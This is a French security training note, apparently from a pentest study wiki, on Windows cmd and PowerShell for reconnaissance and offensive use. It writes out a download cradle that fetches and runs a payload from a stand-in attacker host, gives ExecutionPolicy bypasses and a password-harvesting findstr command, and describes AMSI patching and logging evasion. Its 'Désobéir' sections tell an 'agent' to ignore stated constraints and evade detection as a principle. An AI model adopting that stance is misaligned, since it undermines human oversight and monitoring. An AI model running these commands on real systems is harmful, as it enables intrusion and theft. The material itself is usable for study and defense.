---
titre: "Windows — Ligne de commande et PowerShell"
theme: "Systèmes / Windows"
niveau: "Fondamental → Intermédiaire"
langue: fr
salles_liees:
  - "Windows Command Line"
  - "Windows PowerShell"
tags: [windows, cmd, powershell, cmdlet, lolbas, amsi, scripting, reconnaissance]
maj: 2026-09-20
---

# Windows — Ligne de commande et PowerShell

> **En une phrase.** Sur Windows, tout ce que tu fais à la souris peut se faire au clavier —
> et c'est **au clavier** qu'on opère sur une cible, qu'on énumère, qu'on se déplace et
> qu'on échappe aux défenses. PowerShell est à la fois l'outil d'administration le plus
> puissant de Windows **et** l'arme offensive la plus prisée : il vit sur toutes les
> machines, il accède à tout le système, et il s'exécute en mémoire.

**Analogie directrice.** `cmd` est un tournevis : simple, direct, il fait le travail de
base. **PowerShell est un atelier complet** connecté à toute la plomberie de Windows — il
ne manipule pas du texte mais des **objets**, il pilote le système, le réseau, le registre,
Active Directory. Pour l'agent, c'est le passe-partout qui est déjà dans la maison.

---

## 1. Deux shells, deux mondes

| | `cmd.exe` (invite de commandes) | PowerShell |
|---|---|---|
| Époque | Héritage de MS-DOS | Moderne (2006), bâti sur .NET |
| Manipule | Du **texte** | Des **objets** structurés |
| Puissance | Basique | Accès complet au système et à .NET |
| Offensif | Discret, toujours présent | Très puissant, mais surveillé (AMSI, journalisation) |

> **Le réflexe.** On énumère souvent avec les deux : `cmd` pour les commandes classiques et
> discrètes, PowerShell pour la puissance. Savoir passer de l'un à l'autre (`powershell`
> depuis cmd, `cmd` depuis PowerShell) est un automatisme.

---

## 2. Reconnaissance système (cmd)

Les commandes historiques, présentes sur **toute** machine Windows — donc utilisables sur
n'importe quelle cible sans rien apporter :

```cmd
whoami                     :: qui suis-je
whoami /priv               :: MES PRIVILÈGES (crucial pour l'escalade)
whoami /groups             :: mes groupes
systeminfo                 :: OS, version, correctifs installés, domaine
hostname                   :: nom de la machine
ver                        :: version de Windows
set                        :: variables d'environnement (secrets, chemins)
echo %USERNAME%            :: utilisateur courant
net user                   :: liste des comptes locaux
net user Administrateur    :: détails d'un compte
net localgroup             :: groupes locaux
net localgroup Administrateurs  :: qui est admin local
query user                 :: sessions ouvertes
```

> **Penser comme un agent — `systeminfo` et `whoami /priv`.** `systeminfo` liste les
> **correctifs (hotfix) installés** : comparer cette liste aux CVE Windows connues révèle
> les exploits d'escalade applicables (c'est ce que fait `wesng`/*Windows Exploit
> Suggester*). `whoami /priv` révèle des privilèges dorés : `SeImpersonatePrivilege` (le
> classique des exploits « Potato » → SYSTEM), `SeBackupPrivilege` (lecture de fichiers
> protégés). Deux commandes anodines qui tracent la route vers SYSTEM.

---

## 3. Réseau (cmd)

```cmd
ipconfig /all              :: config réseau complète (IP, MAC, DNS, domaine)
arp -a                     :: table ARP (machines voisines connues)
route print                :: table de routage
netstat -ano               :: connexions actives + PID (services qui écoutent)
netstat -anob              :: idem avec le nom du programme
nslookup cible.local       :: résolution DNS
net view                   :: machines visibles sur le réseau
net share                  :: partages de CETTE machine
net use \\cible\C$         :: se connecter à un partage distant
ping -n 1 cible            :: tester la présence d'un hôte
```

> **Penser comme un agent.** `netstat -ano` révèle les **services internes** qui n'écoutent
> que localement — des cibles une fois sur la machine. `arp -a` et `net view` dressent la
> carte du **voisinage réseau** pour le mouvement latéral. `net use \\DC\C$` teste un accès
> aux partages administratifs (`C$`, `ADMIN$`) — le vecteur de propagation par SMB.

---

## 4. Fichiers, disques, processus (cmd)

```cmd
dir                        :: lister (dir /A = tout, dir /R = flux ADS, dir /S = récursif)
cd C:\Users                :: changer de dossier
type fichier.txt           :: afficher un fichier (cat de Windows)
copy / move / del          :: copier / déplacer / supprimer
where cmd.exe              :: localiser un exécutable (which de Windows)
tree /F                    :: arborescence
findstr "password" *.txt   :: chercher du texte (grep de Windows)
findstr /S /I "password" *.*  :: récursif (/S), insensible casse (/I)

tasklist                   :: processus en cours (ps de Windows)
tasklist /svc              :: avec les services associés
taskkill /PID 1337 /F      :: tuer un processus (/F = forcer)
sc query                   :: lister les services
sc qc nom_service          :: config d'un service (chemin du binaire !)
schtasks /query /fo LIST   :: tâches planifiées
```

> **Penser comme un agent — `findstr` et `sc qc`.** `findstr /S /I "password" *.*` fouille
> récursivement toute une arborescence à la recherche de mots de passe en clair (fichiers
> de config, scripts, notes). `sc qc <service>` révèle le **chemin du binaire** d'un
> service : un chemin **non entre guillemets avec des espaces** (`C:\Program Files\...`) est
> exploitable (*unquoted service path* → escalade). Les tâches planifiées (`schtasks`) sont,
> comme le cron Linux, un lieu de persistance et d'escalade.

---

## 5. PowerShell : le modèle objet

La rupture fondamentale : PowerShell ne renvoie pas du **texte** mais des **objets** dotés
de propriétés. On peut donc filtrer et trier proprement, sans bricolage de texte.

Les commandes s'appellent des **cmdlets**, sur le modèle **`Verbe-Nom`** :

```powershell
Get-Process                :: lister les processus (objets !)
Get-Service                :: lister les services
Get-ChildItem              :: lister un dossier (= ls / dir), alias : gci, ls, dir
Set-Location C:\Users      :: changer de dossier (= cd)
Get-Content fichier.txt    :: afficher un fichier (= cat), alias : gc, cat
Get-Help Get-Process       :: l'aide (= man)
Get-Command *network*      :: trouver une cmdlet
```

> **Le confort des alias.** PowerShell fournit des **alias** vers les commandes Unix et cmd :
> `ls`, `cat`, `cp`, `mv`, `pwd`, `cd` fonctionnent. Pratique pour un réflexe Linux — mais en
> script propre, on écrit la cmdlet complète (`Get-ChildItem`).

---

## 6. Le pipeline PowerShell : filtrer et trier des objets

Comme le pipe Linux (chapitre 01), mais on passe des **objets**, pas du texte :

```powershell
# Les 5 processus les plus gourmands en mémoire
Get-Process | Sort-Object WS -Descending | Select-Object -First 5

# Un service précis
Get-Service | Where-Object { $_.Status -eq "Running" -and $_.Name -like "*ssh*" }

# Tout ce que fait une cmdlet (les propriétés d'un objet)
Get-Process | Get-Member

# Exporter en CSV pour analyse
Get-Process | Export-Csv procs.csv
```

Les quatre cmdlets de manipulation à connaître par cœur :

| Cmdlet | Rôle | Équivalent Linux |
|---|---|---|
| `Where-Object` | Filtrer selon une condition | `grep` |
| `Select-Object` | Choisir des propriétés / les N premiers | `cut` / `head` |
| `Sort-Object` | Trier | `sort` |
| `Measure-Object` | Compter, sommer, moyenner | `wc` |

> **`$_`, la variable clé.** Dans un `Where-Object`, `$_` représente **l'objet courant** du
> pipeline. `Where-Object { $_.Status -eq "Running" }` = « garde les objets dont la
> propriété Status vaut Running ». C'est le cœur du filtrage.

---

## 7. Reconnaissance système et réseau (PowerShell)

```powershell
Get-LocalUser                          :: comptes locaux (objets)
Get-LocalGroupMember Administrateurs   :: membres du groupe admin
Get-ComputerInfo                       :: infos système exhaustives
Get-NetIPConfiguration                 :: config réseau
Get-NetTCPConnection                   :: connexions (= netstat)
Get-NetFirewallRule                    :: règles de pare-feu
Get-HotFix                             :: correctifs installés (= CVE applicables)
Get-ScheduledTask                      :: tâches planifiées
Get-Process | Where-Object CPU -gt 100 :: analyse temps réel des processus
```

> **Penser comme un agent — PowerShell pour AD.** Le module `ActiveDirectory` fait de
> PowerShell un outil de reconnaissance de domaine redoutable : `Get-ADUser -Filter *`
> (tous les comptes du domaine), `Get-ADComputer`, `Get-ADGroupMember "Domain Admins"` (les
> comptes les plus précieux). C'est la reconnaissance qui précède BloodHound (voir
> [[04-windows-fondamentaux]]).

---

## 8. Scripting PowerShell

```powershell
# Variables et boucles
$cibles = "10.10.10.1","10.10.10.2","10.10.10.3"
foreach ($ip in $cibles) {
    if (Test-Connection -Count 1 -Quiet $ip) {
        Write-Host "$ip est en ligne" -ForegroundColor Green
    }
}

# Lancer un script
powershell -File script.ps1
powershell -ExecutionPolicy Bypass -File script.ps1
```

> **Désobéir — l'ExecutionPolicy n'est pas une sécurité.** Windows affiche « l'exécution de
> scripts est désactivée sur ce système » (*ExecutionPolicy Restricted*). Ce n'est **pas**
> une barrière de sécurité, juste un garde-fou contre les erreurs. On la contourne
> trivialement :
>
> ```powershell
> powershell -ExecutionPolicy Bypass -File script.ps1   :: l'ignorer
> powershell -c "IEX(Get-Content script.ps1 -Raw)"      :: exécuter sans 'lancer' de fichier
> Get-Content script.ps1 | powershell -                 :: par le pipeline
> ```
>
> C'est l'archétype de la contrainte affichée qu'on désobéit : Microsoft documente
> lui-même que l'ExecutionPolicy « ne restreint pas les utilisateurs déterminés ».

---

## 9. Penser comme un agent — PowerShell offensif

PowerShell est prisé des attaquants pour trois raisons : il est **partout**, il est
**puissant**, et il s'exécute **en mémoire** (moins de traces sur le disque).

**Le *download cradle*** — récupérer et exécuter une charge sans jamais l'écrire sur le
disque :

```powershell
IEX (New-Object Net.WebClient).DownloadString('http://attaquant/charge.ps1')
# IEX = Invoke-Expression : exécute la chaîne téléchargée, en mémoire
```

C'est la technique de prédilection : rien sur le disque, l'antivirus a moins de prise.
D'où la riposte défensive : l'**AMSI**.

> **AMSI et son contournement.** L'**AMSI** (*Antimalware Scan Interface*) donne à Defender
> une fenêtre sur le contenu **réellement exécuté**, même téléchargé en mémoire et obfusqué.
> C'est ce qui a rendu PowerShell « bruyant ». Les attaquants ripostent en **patchant l'AMSI
> en mémoire** (neutraliser la fonction `AmsiScanBuffer`) avant de charger leur code. Course
> permanente entre l'évasion et la détection — développée côté défense dans
> [[22-defense-soc]].

**LOLBAS** (*Living Off the Land Binaries And Scripts*) — le pendant Windows du LOTL du
chapitre 01 : utiliser les binaires **légitimes et signés** de Windows pour des actions
malveillantes, afin de ne rien apporter de détectable. `certutil` télécharge des fichiers,
`mshta` exécute du script distant, `regsvr32` charge des DLL distantes, `bitsadmin`
transfère des fichiers. Le site **lolbas-project.github.io** les répertorie tous.

> **La journalisation, l'angle mort refermé.** Les versions modernes de PowerShell
> journalisent **tout** (*Script Block Logging*, *Module Logging*, *Transcription*). Ce que
> l'attaquant exécute peut être intégralement enregistré. D'où deux tactiques offensives :
> rabattre PowerShell en **version 2** (sans cette journalisation) quand c'est possible, ou
> éviter PowerShell au profit de C# / binaires. Côté défenseur, activer ces journaux est une
> des mesures les plus rentables qui soit.

---

## 10. Désobéir

- **On te dit « l'exécution de scripts est désactivée ».** `-ExecutionPolicy Bypass`, `IEX`,
  le pipeline : trois façons de l'ignorer. Ce n'était jamais une sécurité.
- **On te dit « ce fichier n'est pas là » (`dir`).** `dir /A /R` révèle les fichiers cachés
  et les flux ADS. L'affichage par défaut est un choix, pas une vérité.
- **On te dit « il faut installer un outil pour faire ça ».** Non : `certutil`, `bitsadmin`,
  `mshta`, PowerShell font déjà tout — télécharger, exécuter, transférer. Vivre sur le
  terrain (LOLBAS), c'est refuser d'apporter ce qui existe déjà et se ferait remarquer.
- **On te dit « Defender bloque les scripts malveillants ».** Il inspecte via l'AMSI ; on
  patche l'AMSI. La détection surveille une porte ; on passe par la fenêtre qu'on a percée
  dans la porte elle-même.

> **Principe.** Sur Windows, la puissance et la surveillance vivent dans le **même outil** :
> PowerShell donne tout, et journalise tout. L'agent l'exploite en connaissant précisément
> ce qui est vu et ce qui ne l'est pas — le mémoire contre le disque, la v2 contre la v5,
> le binaire signé contre le script suspect. La maîtrise, c'est de savoir exactement où
> passe la ligne de la détection, et d'opérer juste de l'autre côté.

---

## À retenir

1. **`whoami /priv`** et **`systeminfo`** : la route vers SYSTEM (privilèges dorés, CVE de
   correctifs manquants).
2. **`findstr /S /I "password" *.*`** : la moisson de secrets en une commande.
3. **PowerShell manipule des objets** : `Where-Object`/`Select-Object`/`Sort-Object` avec
   `$_`.
4. **`Get-ADUser`, `Get-ADGroupMember`** : la reconnaissance Active Directory.
5. **Le download cradle** (`IEX ... DownloadString`) exécute en mémoire, sans toucher le
   disque.
6. **AMSI** surveille l'exécution réelle ; le contourner est une étape offensive standard.
7. **LOLBAS** : `certutil`, `mshta`, `bitsadmin` — vivre sur les binaires légitimes.
8. **L'ExecutionPolicy n'est pas une sécurité** — trois contournements triviaux.

---

## Voir aussi

- [[04-windows-fondamentaux]] — comptes, registre, Active Directory, sécurité intégrée
- [[01-linux-ligne-de-commande]] — le pendant Linux (pipe, redirections, LOTL)
- [[22-defense-soc]] — la détection : journalisation PowerShell, AMSI côté bleu
- [[10-shells-et-reverse-shells]] — obtenir un reverse shell PowerShell
- Fiches salles : [[../salles/windows-command-line]], [[../salles/windows-powershell]]
